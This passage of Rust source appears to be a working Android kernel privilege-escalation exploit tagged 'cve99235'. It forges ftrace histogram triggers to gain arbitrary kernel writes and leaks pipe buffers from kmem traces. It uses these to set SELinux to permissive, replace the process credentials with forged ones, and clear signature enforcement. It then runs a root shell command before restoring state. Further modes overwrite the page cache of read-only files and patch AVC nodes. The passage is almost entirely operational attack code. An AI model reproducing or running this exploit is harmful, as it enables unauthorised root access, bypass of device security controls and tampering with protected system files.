    for _ in 0..48 {
        if node == h || (node >> 48) != 0xffff {
            break;
        }
        let td = node.wrapping_sub(ctx.profile.evd_list);
        let prv = kr64(td + ctx.profile.evd_priv)?;
        let cops = kr64(td + ctx.profile.evd_cmdops)?;
        if cops == ctx.thcmd() && prv != pay && kr64(prv + ctx.profile.htd_file)? == fp {
            return Ok(td);
        }
        node = kr64(node + 8)?;
    }
    Err("h3 trigger not found".into())
}

fn find_task(ctx: &Ctx, maxwalk: usize) -> Result<u64, String> {
    let head = ctx.init_task() + ctx.profile.task_tasks;
    let mypid = std::process::id();
    for _restart in 0..10 {
        let mut node = match kr64(head + 8) {
            Ok(n) => n,
            Err(_) => continue,
        };
        for _ in 0..maxwalk {
            if node == head {
                break;
            }
            if (node >> 48) != 0xffff {
                break;
            }
            let task = node.wrapping_sub(ctx.profile.task_tasks);
            let mut addrs = [0u64; 9];
            for (i, x) in addrs.iter_mut().enumerate() {
                *x = if i < 8 {
                    node + 8 + i as u64
                } else {
                    task + ctx.profile.task_pid
                };
            }
            let s = match kr_batch(&addrs) {
                Ok(s) => s,
                Err(_) => break,
            };
            let mut prev = 0u64;
            for (i, f) in s.iter().enumerate().take(8) {
                prev |= (f.first().copied().unwrap_or(0) as u64) << (8 * i);
            }
            if prev == 0xdead000000000100 || prev == 0xdead000000000122 || (prev >> 48) != 0xffff {
                break;
            }
            let pidb = s[8].first().copied().unwrap_or(0);
            if pidb == (mypid & 0xff) as u8 {
                if let Ok(pid) = kr64(task + ctx.profile.task_pid) {
                    if pid as u32 == mypid {
                        eprintln!("task=0x{task:x}");
                        return Ok(task);
                    }
                }
            }
            node = prev;
        }
        std::thread::sleep(std::time::Duration::from_millis(20));
    }
    Err("task walk failed".into())
}

/* ---------------- prep / fire ---------------- */
struct Prep {
    pay: u64,
    h3t: u64,
    h2: String,
    _tx: UnixDatagram,
    _rx: UnixDatagram,
}

enum VKind {
    Fixed(u64),
    Cred, /* pay + CRED_OFF */
}

fn do_prep(
    ctx: &Ctx,
    old: &OldCred,
    name: &str,
    t: u64,
    vkind: VKind,
    with_cred: bool,
    maxwalk: usize,
) -> Result<Prep, String> {
    eprintln!("== prep {name} T=0x{t:x}");
    if wf_ok(POW, "hist:name=h1x:keys=common_pid").is_err() {
        return Err("H1 create failed".into());
    }
    let pay = match named_h1(ctx) {
        Ok(p) => p,
        Err(e) => {
            eprintln!("walk h1 failed");
            return Err(e);
        }
    };
    let fp = match find_fpower(ctx, pay) {
        Ok(f) => f,
        Err(e) => {
            eprintln!("walk F_power failed");
            return Err(e);
        }
    };
    let h2cmd = format!(
        "hist:name={}:keys=common_pid:onmatch(power.suspend_resume).cc_99235(val)",
        name
    );
    if wf_ok(RSS, &h2cmd).is_err() {
        return Err("H2 create failed".into());
    }
    let h3t = match find_h3(ctx, fp, pay) {
        Ok(h) => h,
        Err(e) => {
            eprintln!("walk h3 failed");
            let _ = wf_ok(RSS, &format!("!{h2cmd}"));
            let _ = wf_ok(POW, "!hist:name=h1x:keys=common_pid");
            return Err(e);
        }
    };
    eprintln!("PAY=0x{pay:x} H3T=0x{h3t:x}");
    let v = match vkind {
        VKind::Fixed(v) => v,
        VKind::Cred => pay + ctx.profile.cred_off,
    };
    let pl = build_payload(ctx, pay, h3t, t, v, old, with_cred);
    let (tx, rx) = UnixDatagram::pair().map_err(|e| format!("socketpair: {e}"))?;
    let big: i32 = 16 << 20;
    unsafe {
        setsockopt(tx.as_raw_fd(), 1, 7, &big, 4); /* SO_SNDBUF */
        setsockopt(rx.as_raw_fd(), 1, 8, &big, 4); /* SO_RCVBUF */
    }
    wf_ok(POW, "!hist:name=h1x:keys=common_pid").map_err(|_| "del_h1 failed")?;
    let mut made = 0usize;
    let mut ok = false;
    for round in 1..=4 {
        for _ in 0..512 {
            match tx.send(&pl) {
                Ok(n) if n == pl.len() => made += 1,
                _ => break,
            }
        }
        eprintln!("round {round} made={made} verify:");
        ok = verify_slot(ctx, pay, h3t, t, v, old, with_cred);
        if ok {
            break;
        }
    }
    let _ = maxwalk;
    if !ok {
        let _ = wf_ok(RSS, &format!("!{h2cmd}"));
        let _ = wf_ok(POW, "!hist:keys=common_pid:synthetic_val=val");
        let _ = wf_ok(POW, "!hist:name=h1x:keys=common_pid");
        return Err("slot not verified".into());
    }
    Ok(Prep {
        pay,
        h3t,
        h2: name.to_string(),
        _tx: tx,
        _rx: rx,
    })
}

fn do_fire(p: &Prep) {
    let cmd = format!(
        "!hist:name={}:keys=common_pid:onmatch(power.suspend_resume).cc_99235(val)",
        p.h2
    );
    eprintln!("fire {} ...", p.h2);
    wf(RSS, &cmd);
}

fn wf_ok(path: &str, s: &str) -> Result<(), ()> {
    match OpenOptions::new().write(true).open(path) {
        Ok(mut f) => match f.write_all(s.as_bytes()) {
            Ok(_) => Ok(()),
            Err(_) => Err(()),
        },
        Err(_) => Err(()),
    }
}

fn cleanup_start() {
    for name in ["h2a", "h2b", "h2c", "h2e", "h2p", "h2r", "h2x", "h2y"] {
        wf(
            RSS,
            &format!(
                "!hist:name={name}:keys=common_pid:onmatch(power.suspend_resume).cc_99235(val)"
            ),
        );
    }
    wf(POW, "!hist:keys=common_pid:synthetic_val=val");
    wf(POW, "!hist:name=h1x:keys=common_pid");
}

fn read_old_cred(ctx: &Ctx, task: u64) -> Result<OldCred, String> {
    let cred = kr64(task + ctx.profile.task_cred)?;
    eprintln!("old_cred=0x{cred:x}");
    Ok(OldCred {
        ptr: cred,
        security: kr64(cred + ctx.profile.cred_security)?,
        user: kr64(cred + ctx.profile.cred_user)?,
        user_ns: kr64(cred + ctx.profile.cred_user_ns)?,
        ucounts: kr64(cred + ctx.profile.cred_ucounts)?,
        group: kr64(cred + ctx.profile.cred_group)?,
    })
}

/* ---------------- page-cache write verification ---------------------------
 * Minimal check of the 99490-style page-cache write with this harness's
 * arbitrary 8-byte write: leak a fresh pipe's bufs (kmem raw trace), splice
 * one byte so pipe_buffer[0] holds a page-cache page, fire
 * flags = PIPE_BUF_FLAG_CAN_MERGE (0x10) at bufs+0x18, write through the
 * pipe and read the merged bytes back from the file's page cache.
 * ------------------------------------------------------------------------ */
const KMEM_EVS: [&str; 3] = ["kmem:kmalloc", "kmem:kmem_cache_alloc", "kmem:kfree"];

/// The rss_stat trigger's enable_event/disable_event entries are *actions*:
/// they run when the trigger event fires, so a page-fault kick is required
/// after registering them (the 99490 engine did the same with trace::kick()).
fn wf_kmem_enable() {
    for ev in KMEM_EVS {
        wf(RSS, &format!("!enable_event:{ev}"));
        wf(RSS, &format!("enable_event:{ev}"));
    }
    fire_page();
}
fn wf_kmem_disable() {
    for ev in KMEM_EVS {
        wf(RSS, &format!("disable_event:{ev}"));
    }
    fire_page();
    for ev in KMEM_EVS {
        wf(RSS, &format!("!disable_event:{ev}"));
        wf(RSS, &format!("!enable_event:{ev}"));
    }
}

fn read_raw_cpu(cpu: usize) -> Vec<u8> {
    use std::io::Read;
    let mut out = Vec::new();
    if let Ok(mut f) = OpenOptions::new()
        .read(true)
        .custom_flags(0x800 /* O_NONBLOCK: 0o4000 */)
        .open(format!("{TR}/per_cpu/cpu{cpu}/trace_pipe_raw"))
    {
        let mut buf = [0u8; 65536];
        loop {
            match f.read(&mut buf) {
                Ok(0) => break,
                Ok(n) => {
                    out.extend_from_slice(&buf[..n]);
                    if out.len() > (8 << 20) {
                        break;
                    }
                }
                Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => break,
                Err(_) => break,
            }
        }
    }
    out
}

/// (pid, ptr, bytes_req) from one 4 KiB ring page.
fn parse_kmem_page(buf: &[u8], base: usize) -> Vec<(u32, u64, u64)> {
    let mut out = Vec::new();
    if base + 16 > buf.len() {
        return out;
    }
    let commit = u64::from_le_bytes(buf[base + 8..base + 16].try_into().unwrap()) as usize;
    let mut o = base + 16;
    let end = (base + 16 + commit).min(base + 4096).min(buf.len());
    while o + 4 <= end {
        let hdr = u32::from_le_bytes(buf[o..o + 4].try_into().unwrap());
        let tl = (hdr & 31) as usize;
        let td = hdr >> 5;
        let mut data = false;
        let total;
        if tl == 29 {
            if td == 0 || o + 8 > end {
                break;
            }
            total = 4 + u32::from_le_bytes(buf[o + 4..o + 8].try_into().unwrap()) as usize;
        } else if tl == 30 || tl == 31 {
            total = 8;
        } else if tl == 0 {
            if o + 8 > end {
                break;
            }
            total = 4 + u32::from_le_bytes(buf[o + 4..o + 8].try_into().unwrap()) as usize;
            data = true;
        } else {
            total = 4 + tl * 4;
            data = true;
        }
        let p = o + if tl == 0 { 8 } else { 4 };
        let payload_end = o + total;
        if data && total >= 28 && p + 24 <= payload_end && p + 24 <= end {
            let pid = u32::from_le_bytes(buf[p + 4..p + 8].try_into().unwrap());
            let ptr = u64::from_le_bytes(buf[p + 16..p + 24].try_into().unwrap());
            let req = if p + 40 <= payload_end && p + 40 <= end {
                u64::from_le_bytes(buf[p + 24..p + 32].try_into().unwrap())
            } else {
                0
            };
            out.push((pid, ptr, req));
        }
        if total < 4 {
            break;
        }
        o += total;
    }
    out
}

fn leak_pipe_bufs(me: u32) -> Option<([i32; 2], u64)> {
    wf_kmem_enable();
    wf_trunc(TRACE, "");
    wf(TON, "1\n");
    let mut fds = [0i32; 2];
    let r = unsafe { syscall(59, fds.as_mut_ptr() as i64, 0i64, 0i64) };
    wf(TON, "0\n");
    wf_kmem_disable();
    if r != 0 {
        return None;
    }
    let mut found = None;
    let mut seen = 0usize;
    let mut total_bytes = 0usize;
    for cpu in 0..8 {
        let buf = read_raw_cpu(cpu);
        total_bytes += buf.len();
        let mut base = 0;
        while base + 4096 <= buf.len() {
            for (pid, ptr, req) in parse_kmem_page(&buf, base) {
                if req == 640 && (ptr >> 48) == 0xffff {
                    seen += 1;
                }
                if pid == me && req == 640 && (ptr >> 48) == 0xffff {
                    found = Some(ptr);
                }
            }
            base += 4096;
        }
    }
    eprintln!("leak: pipe2_rc={r} raw_bytes={total_bytes} req640_seen={seen} found={found:?}");
    found.map(|p| (fds, p))
}

fn read_at(f: &mut std::fs::File, off: usize, len: usize) -> Option<Vec<u8>> {
    use std::os::unix::fs::FileExt;
    let mut v = vec![0u8; len];
    f.read_exact_at(&mut v, off as u64).ok().map(|_| v)
}

fn run_pagecache(ctx: &Ctx, maxwalk: usize) -> ! {
    // CVE99235_PW_FILE/OFF/DATA: generic page-cache write to an existing
    // read-only file at a page-unaligned offset (e.g. libbase hook/cave).
    let pw_file = std::env::var("CVE99235_PW_FILE").unwrap_or_default();
    let custom = !pw_file.is_empty();
    let test_path: String = if custom {
        pw_file
    } else {
        "/data/local/tmp/cve99235-dptest".into()
    };
    let off: usize = if custom {
        usize::from_str_radix(
            std::env::var("CVE99235_PW_OFF")
                .unwrap_or_default()
                .trim_start_matches("0x"),
            16,
        )
        .unwrap_or(0)
    } else {
        0x20
    };
    let payload: Vec<u8> = if custom {
        let h = std::env::var("CVE99235_PW_DATA").unwrap_or_default();
        let b: Vec<char> = h.trim().chars().collect();
        let mut v = Vec::with_capacity(b.len() / 2);
        let mut i = 0;
        while i + 1 < b.len() {
            let pair: String = b[i..i + 2].iter().collect();
            v.push(u8::from_str_radix(&pair, 16).unwrap_or(0));
            i += 2;
        }
        v
    } else {
        b"P3PAGECACHE".to_vec()
    };
    if off == 0 || off % 4096 == 0 || (off % 4096) + payload.len() > 4096 || payload.is_empty() {
        eprintln!(
            "PAGECACHE_WRITE=fail(bad off/len) off=0x{off:x} len={}",
            payload.len()
        );
        std::process::exit(2);
    }
    eprintln!(
        "pagewrite: file={test_path} off=0x{off:x} len={}",
        payload.len()
    );
    let me = std::process::id();
    let old = OldCred::default();

    wf(SYN, "cc_99235 int val");

    /* A: park payloads (ok_to_free_tracepoints = 0). */
    let mut okt = [0u64; 9];
    for (i, x) in okt.iter_mut().enumerate() {
        *x = ctx.oktf() + i as u64;
    }
    let va = match kr_batch(&okt) {
        Ok(s) => {
            let mut v = 0u64;
            for (i, f) in s.iter().enumerate().take(8) {
                v |= (f.first().copied().unwrap_or(0) as u64) << (8 * i);
            }
            v & !0xff
        }
        Err(e) => {
            eprintln!("oktf read failed: {e}");
            std::process::exit(2);
        }
    };
    match do_prep(
        ctx,
        &old,
        "h2a",
        ctx.oktf(),
        VKind::Fixed(va),
        false,
        maxwalk,
    ) {
        Ok(p) => do_fire(&p),
        Err(e) => {
            eprintln!("prep A failed: {e}");
            std::process::exit(3);
        }
    }
    eprintln!("pagecache: A parked");

    if !custom {
        /* Test file: known content, mode 0444, page cache is the write target. */
        let content: Vec<u8> = (0..64u8).map(|i| b'A' + (i & 0x1f)).collect();
        let _ = fs::remove_file(&test_path);
        if let Err(e) = fs::write(&test_path, &content) {
            eprintln!("test file write: {e}");
            std::process::exit(4);
        }
        let _ = fs::set_permissions(
            &test_path,
            <std::fs::Permissions as std::os::unix::fs::PermissionsExt>::from_mode(0o444),
        );
    }
    let mut f = match OpenOptions::new().read(true).open(&test_path) {
        Ok(f) => f,
        Err(e) => {
            eprintln!("file open: {e}");
            std::process::exit(4);
        }
    };
    let orig = match read_at(&mut f, off, payload.len()) {
        Some(v) => v,
        None => {
            eprintln!("orig read failed");
            std::process::exit(4);
        }
    };

    /* Fresh pipe + bufs leak + splice one byte so pipe_buffer[0] is at OFF-1. */
    let (fds, bufs) = match leak_pipe_bufs(me) {
        Some(v) => v,
        None => {
            eprintln!("PAGECACHE_LEAK=fail");
            if !custom {
                let _ = fs::remove_file(&test_path);
            }
            std::process::exit(5);
        }
    };
    eprintln!("pagecache: bufs=0x{bufs:x}");
    let mut off_in: i64 = (off as i64) - 1;
    let sp = unsafe {
        syscall(
            76,
            f.as_raw_fd() as i64,
            &mut off_in as *mut i64 as i64,
            fds[1] as i64,
            0i64,
            1i64,
            0i64,
        )
    };
    if sp != 1 {
        eprintln!("splice={sp}");
    }
    let pre = kr64(bufs + 0x18).unwrap_or(0xdead_beef);
    eprintln!("pagecache: flags_pre=0x{pre:x}");

    /* Fire: pipe_buffer.flags = 0x10 (CAN_MERGE) at bufs+0x18. */
    match do_prep(
        ctx,
        &old,
        "h2p",
        bufs + 0x18,
        VKind::Fixed(0x10),
        false,
        maxwalk,
    ) {
        Ok(p) => do_fire(&p),
        Err(e) => {
            eprintln!("prep flags failed: {e}");
            unsafe {
                syscall(57, fds[0] as i64);
                syscall(57, fds[1] as i64);
            }
            if !custom {
                let _ = fs::remove_file(&test_path);
            }
            std::process::exit(3);
        }
    }
    let post = kr64(bufs + 0x18).unwrap_or(0);
    eprintln!("pagecache: flags_post=0x{post:x}");

    /* write() through the pipe must merge into the page cache at OFF. */
    let w = unsafe {
        syscall(
            64,
            fds[1] as i64,
            payload.as_ptr() as i64,
            payload.len() as i64,
        )
    };
    let back = read_at(&mut f, off, payload.len()).unwrap_or_default();
    let write_ok = w == payload.len() as i64 && back == payload.to_vec();
    eprintln!(
        "pagecache: pipe_write={w} read_back={:?} ok={write_ok}",
        String::from_utf8_lossy(&back)
    );

    /* Cleanup: drop the pipe (and its dirty test page) and the test file. */
    unsafe {
        syscall(57, fds[0] as i64);
        syscall(57, fds[1] as i64);
    }
    if !custom {
        let _ = fs::remove_file(&test_path);
    }
    wf(SYN, "!cc_99235");
    cleanup_start();
    wf_kmem_disable();
    wf(TON, "0\n");
    println!(
        "PAGECACHE_WRITE={} FLAGS=0x{post:x} ORIG={:?} READBACK={:?}",
        if write_ok { "ok" } else { "fail" },
        String::from_utf8_lossy(&orig),
        String::from_utf8_lossy(&back)
    );
    std::process::exit(if write_ok { 0 } else { 6 });
}

fn disp_hex(tag: &str) -> u64 {
    std::env::var(tag)
        .ok()
        .and_then(|s| u64::from_str_radix(s.trim().trim_start_matches("0x"), 16).ok())
        .unwrap_or(0)
}

/// Two arbitrary 8-byte kernel writes (the AVC node patch): T1/V1 and
/// One arbitrary 8-byte write `*(u64*)T = V` through the forged
/// tracepoint -> tracepoint_update_call -> __static_call_update path.
/// T/V from CVE99235_W8_T / CVE99235_W8_V; result verified with kr64.
fn run_w8(ctx: &Ctx, maxwalk: usize) -> ! {
    // Base + offset are added here (the device shell's 64-bit hex math on
    // kernel addresses is unreliable), so callers can pass e.g. isec+0x1c.
    let t = disp_hex("CVE99235_W8_T").wrapping_add(disp_hex("CVE99235_W8_OFF"));
    let v = disp_hex("CVE99235_W8_V");
    if t == 0 {
        eprintln!("W8=fail(no target)");
        std::process::exit(2);
    }
    let old = OldCred::default();
    wf(SYN, "cc_99235 int val");
    /* A: park payloads (ok_to_free_tracepoints = 0, neighbours preserved). */
    let mut okt = [0u64; 9];
    for (i, x) in okt.iter_mut().enumerate() {
        *x = ctx.oktf() + i as u64;
    }
    let va = match kr_batch(&okt) {
        Ok(s) => {
            let mut vv = 0u64;
            for (i, f) in s.iter().enumerate().take(8) {
                vv |= (f.first().copied().unwrap_or(0) as u64) << (8 * i);
            }
            vv & !0xff
        }
        Err(e) => {
            eprintln!("oktf read failed: {e}");
            std::process::exit(2);
        }
    };
    match do_prep(
        ctx,
        &old,
        "h2a",
        ctx.oktf(),
        VKind::Fixed(va),
        false,
        maxwalk,
    ) {
        Ok(p) => do_fire(&p),
        Err(e) => {
            eprintln!("prep A failed: {e}");
            std::process::exit(3);
        }
    }
    eprintln!("w8: A parked");
    /* The single arbitrary write. */
    match do_prep(ctx, &old, "h2w", t, VKind::Fixed(v), false, maxwalk) {
        Ok(p) => do_fire(&p),
        Err(e) => {
            eprintln!("prep W failed: {e}");
            wf(SYN, "!cc_99235");
            cleanup_start();
            wf_kmem_disable();
            wf(TON, "0\n");
            std::process::exit(4);
        }
    }
    let got = kr64(t).unwrap_or(0);
    let ok = got == v;
    eprintln!("w8: T=0x{t:x} V=0x{v:x} R=0x{got:x} ok={ok}");
    wf(SYN, "!cc_99235");
    cleanup_start();
    wf_kmem_disable();
    wf(TON, "0\n");
    println!(
        "W8={} T=0x{t:x} V=0x{v:x} R=0x{got:x}",
        if ok { "ok" } else { "fail" }
    );
    std::process::exit(if ok { 0 } else { 6 });
}

/// T2/V2 from CVE99235_AVC_*, verified by reading the targets back.
fn run_avcpatch(ctx: &Ctx, maxwalk: usize) -> ! {
    let old = OldCred::default();
    wf(SYN, "cc_99235 int val");
    let mut okt = [0u64; 9];
    for (i, x) in okt.iter_mut().enumerate() {
        *x = ctx.oktf() + i as u64;
    }
    let va = match kr_batch(&okt) {
        Ok(s) => {
            let mut v = 0u64;
            for (i, f) in s.iter().enumerate().take(8) {
                v |= (f.first().copied().unwrap_or(0) as u64) << (8 * i);
            }
            v & !0xff
        }
        Err(e) => {
            eprintln!("oktf read failed: {e}");
            std::process::exit(2);
        }
    };
    match do_prep(
        ctx,
        &old,
        "h2a",
        ctx.oktf(),
        VKind::Fixed(va),
        false,
        maxwalk,
    ) {
        Ok(p) => do_fire(&p),
        Err(e) => {
            eprintln!("prep A failed: {e}");
            std::process::exit(3);
        }
    }
    eprintln!("avcpatch: A parked");
    let node = disp_hex("CVE99235_AVC_NODE");
    let t1 = node.wrapping_add(8);
    let t2 = node.wrapping_add(0x10);
    let mut v1 = disp_hex("CVE99235_AVC_V1");
    let mut v2 = disp_hex("CVE99235_AVC_V2");
    if v1 == 0 {
        v1 = 0xffff_ffff_0000_0004;
    }
    if v2 == 0 {
        v2 = 0xffff_ffff_0000_0000;
    }
    if node == 0 {
        eprintln!("AVCPATCH=fail(bad targets)");
        std::process::exit(2);
    }
    // Fail closed: the AVC node may have been reclaimed since discovery;
    // re-verify (ssid/tsid pair, tclass) before any write.
    let q = kr64(node).unwrap_or(0);
    let tv = kr64(node.wrapping_add(8)).unwrap_or(0);
    eprintln!("avcpatch: node=0x{node:x} q=0x{q:x} t=0x{tv:x}");
    if q != 0x0000_0056_0000_0056u64 || (tv & 0xffff) != 4 {
        wf(SYN, "!cc_99235");
        cleanup_start();
        wf_kmem_disable();
        wf(TON, "0\n");
        println!("AVCPATCH=fail(node verify q=0x{q:x} t=0x{tv:x})");
        std::process::exit(7);
    }
    let mut ok = true;
    for (tag, t, v) in [("h2w1", t1, v1), ("h2w2", t2, v2)] {
        match do_prep(ctx, &old, tag, t, VKind::Fixed(v), false, maxwalk) {
            Ok(p) => do_fire(&p),
            Err(e) => {
                eprintln!("{tag} prep failed: {e}");
                ok = false;
                break;
            }
        }
    }
    let r1 = kr64(t1).unwrap_or(0);
    let r2 = kr64(t2).unwrap_or(0);
    eprintln!("avcpatch: t1=0x{t1:x} want1=0x{v1:x} got1=0x{r1:x} | t2=0x{t2:x} want2=0x{v2:x} got2=0x{r2:x}");
    ok = ok && r1 == v1 && r2 == v2;
    wf(SYN, "!cc_99235");
    cleanup_start();
    wf_kmem_disable();
    wf(TON, "0\n");
    println!(
        "AVCPATCH={} T1=0x{t1:x} V1=0x{v1:x} R1=0x{r1:x} T2=0x{t2:x} V2=0x{v2:x} R2=0x{r2:x}",
        if ok { "ok" } else { "fail" }
    );
    std::process::exit(if ok { 0 } else { 6 });
}

fn main() {
    let args: Vec<String> = std::env::args().collect();
    if args.len() < 2 {
        eprintln!("usage: cve99235 <slide_hex|auto> [maxwalk]");
        std::process::exit(1);
    }
    if args[1].eq_ignore_ascii_case("kaslrleak") {
        let profile = match Profile::from_env() {
            Ok(Some(p)) => p,
            Ok(None) => Profile::target(),
            Err(e) => { eprintln!("99235 kaslrleak profile error: {e}"); std::process::exit(78); }
        };
        match derive_slide(&profile) {
            Ok(s) => { println!("[kaslrleak] slide=0x{s:x} OK"); std::process::exit(0); }
            Err(e) => { eprintln!("[kaslrleak] slide failed: {e}"); std::process::exit(78); }
        }
    }
    let auto_slide = args[1].trim().eq_ignore_ascii_case("auto");
    let mut slide = if auto_slide {
        0
    } else {
        u64::from_str_radix(args[1].trim_start_matches("0x"), 16).unwrap_or(0)
    };
    let maxwalk = args
        .get(2)
        .and_then(|s| s.parse::<usize>().ok())
        .unwrap_or(400);
    let (profile, profile_from_env) = match Profile::from_env() {
        Ok(Some(profile)) => {
            eprintln!("profile release={} path=env", profile.release);
            (profile, true)
        }
        Ok(None) => (Profile::target(), false),
        Err(e) => {
            eprintln!("99235 profile error: {e}; refusing before any kernel write");
            std::process::exit(78);
        }
    };
    if !profile_from_env
        && std::env::var("CVE99235_IGNORE_RELEASE")
            .map(|v| v.trim() == "1")
            .unwrap_or(false)
            == false
    {
        if let Ok(running) = profile::running_release() {
            if let Err(e) = profile.validate_release(&running) {
                eprintln!("{e}; set CVE99235_PROFILE or CVE99235_IGNORE_RELEASE=1");
                std::process::exit(78);
            }
        }
    }
    if auto_slide {
        match derive_slide(&profile) {
            Ok(s) => {
                slide = s;
                eprintln!("auto slide=0x{s:x}");
            }
            Err(e) => {
                eprintln!("auto slide failed: {e}; pass <slide_hex> instead");
                std::process::exit(78);
            }
        }
    }
    let ctx = Ctx { slide, profile };
    let mode = std::env::var("CVE99235_MODE").unwrap_or_else(|_| "cmd".to_string());
    if mode != "cmd" {
        eprintln!("unsupported EK99235 mode {mode}; this payload only hands off to the finalizer");
        std::process::exit(2);
    }
    let cmd = std::env::var("CVE99235_CMD").unwrap_or_default();
    if cmd.trim().is_empty() {
        eprintln!("EK99235_CMD is required (path to the unified finalizer)");
        std::process::exit(2);
    }
    pin_cpu(6);
    eprintln!(
        "pid={} uid={} slide=0x{:x} GF=0x{:x} TE=0x{:x}",
        std::process::id(),
        unsafe { syscall(174) },
        slide,
        ctx.global(),
        ctx.te_reg()
    );

    if String::from_utf8_lossy(&rf(RSS)).contains("cc_99235") {
        eprintln!("leftover H2 present, refusing (hard reset to clean)");
        std::process::exit(9);
    }
    cleanup_start();
    let task = match find_task(&ctx, maxwalk) {
        Ok(t) => t,
        Err(e) => {
            eprintln!("TASK WALK FAILED: {e}");
            std::process::exit(2);
        }
    };
    let old = match read_old_cred(&ctx, task) {
        Ok(o) => o,
        Err(e) => {
            eprintln!("old cred read failed: {e}");
            std::process::exit(2);
        }
    };
    /* read ok_to_free_tracepoints (8-byte window, clear the bool byte) */
    let mut okt = [0u64; 9];
    for (i, x) in okt.iter_mut().enumerate() {
        *x = ctx.oktf() + i as u64;
    }
    let va = match kr_batch(&okt) {
        Ok(s) => {
            let mut v = 0u64;
            for (i, f) in s.iter().enumerate().take(8) {
                v |= (f.first().copied().unwrap_or(0) as u64) << (8 * i);
            }
            eprintln!("ok_to_free=0x{v:x} -> 0x{:x}", v & !0xff);
            v & !0xff
        }
        Err(e) => {
            eprintln!("oktf read failed: {e}");
            std::process::exit(2);
        }
    };
    wf(SYN, "cc_99235 int val");

    /* A: ok_to_free_tracepoints = 0 */
    let a = match do_prep(
        &ctx,
        &old,
        "h2a",
        ctx.oktf(),
        VKind::Fixed(va),
        false,
        maxwalk,
    ) {
        Ok(p) => p,
        Err(e) => {
            eprintln!("prep A failed: {e}");
            std::process::exit(3);
        }
    };
    do_fire(&a);

    /* E: selinux_state.enforcing = 0 (preserve neighbours) */
    {
        let mut sa = [0u64; 9];
        for (i, x) in sa.iter_mut().enumerate() {
            *x = ctx.selinux() + i as u64;
        }
        let vs = match kr_batch(&sa) {
            Ok(s) => {
                let mut v = 0u64;
                for (i, f) in s.iter().enumerate().take(8) {
                    v |= (f.first().copied().unwrap_or(0) as u64) << (8 * i);
                }
                v
            }
            Err(e) => {
                eprintln!("selinux read failed: {e}");
                std::process::exit(3);
            }
        };
        eprintln!("selinux_state=0x{vs:x} -> permissive");
        match do_prep(
            &ctx,
            &old,
            "h2e",
            ctx.selinux(),
            VKind::Fixed(vs & !0xff),
            false,
            maxwalk,
        ) {
            Ok(p) => do_fire(&p),
            Err(e) => {
                eprintln!("prep E failed: {e}");
                std::process::exit(3);
            }
        }
    }

    /* B: task->real_cred = fake cred */
    let b = match do_prep(
        &ctx,
        &old,
        "h2b",
        task + ctx.profile.task_real_cred,
        VKind::Cred,
        true,
        maxwalk,
    ) {
        Ok(p) => p,
        Err(e) => {
            eprintln!("prep B failed: {e}");
            std::process::exit(3);
        }
    };
    let fake_cred = b.pay + ctx.profile.cred_off;
    do_fire(&b);

    /* C: task->cred = fake cred */
    let c = match do_prep(
        &ctx,
        &old,
        "h2c",
        task + ctx.profile.task_cred,
        VKind::Fixed(fake_cred),
        false,
        maxwalk,
    ) {
        Ok(p) => p,
        Err(e) => {
            eprintln!("prep C failed: {e}");
            std::process::exit(3);
        }
    };
    do_fire(&c);

    eprintln!(
        "uid={} euid={} (fake cred active)",
        unsafe { syscall(174) },
        unsafe { syscall(175) }
    );
    if let Err(e) = self_clear_sig_enforce(&ctx, &old, maxwalk) {
        eprintln!("SIGCLEAR=failed: {e}");
        std::process::exit(9);
    }

    if let Ok(sf) = std::env::var("CVE99235_SLIDE_FILE") {
        let _ = std::fs::write(&sf, format!("0x{:x}\n", slide));
    }
    // The only exec boundary after privilege gain: the finalizer owns the
    // selected loader, manager registration proof, and enforce restoration.
    eprintln!("exec /system/bin/sh as uid {} (SELinux permissive)", unsafe { syscall(174) });
    let status = std::process::Command::new("/system/bin/sh")
        .arg("-c")
        .arg(&cmd)
        .status();
    eprintln!("finalizer status={status:?}");
    /* restore the original credentials (self-cleaning: no holder needed) */
    if let Ok(p) = do_prep(
        &ctx,
        &old,
        "h2x",
        task + ctx.profile.task_real_cred,
        VKind::Fixed(old.ptr),
        false,
        maxwalk,
    ) {
        do_fire(&p);
    }
    if let Ok(p) = do_prep(
        &ctx,
        &old,
        "h2y",
        task + ctx.profile.task_cred,
        VKind::Fixed(old.ptr),
        false,
        maxwalk,
    ) {
        do_fire(&p);
    }
    eprintln!("creds restored uid={}", unsafe { syscall(174) });

    /* R: restore selinux enforcing */
    {
        let mut sa = [0u64; 9];
        for (i, x) in sa.iter_mut().enumerate() {
            *x = ctx.selinux() + i as u64;
        }
        let vs = kr_batch(&sa)
            .map(|s| {
                let mut v = 0u64;
                for (i, f) in s.iter().enumerate().take(8) {
                    v |= (f.first().copied().unwrap_or(0) as u64) << (8 * i);
                }
                v
            })
            .unwrap_or(0);
        eprintln!("pre-restore selinux_state=0x{vs:x}");
        if let Ok(p) = do_prep(
            &ctx,
            &old,
            "h2r",
            ctx.selinux(),
            VKind::Fixed(vs | 1),
            false,
            maxwalk,
        ) {
            do_fire(&p);
        }
    }
    wf(SYN, "!cc_99235");
    wf(SYN, "!hbv");
    unsafe {
        _exit(0);
    }
}
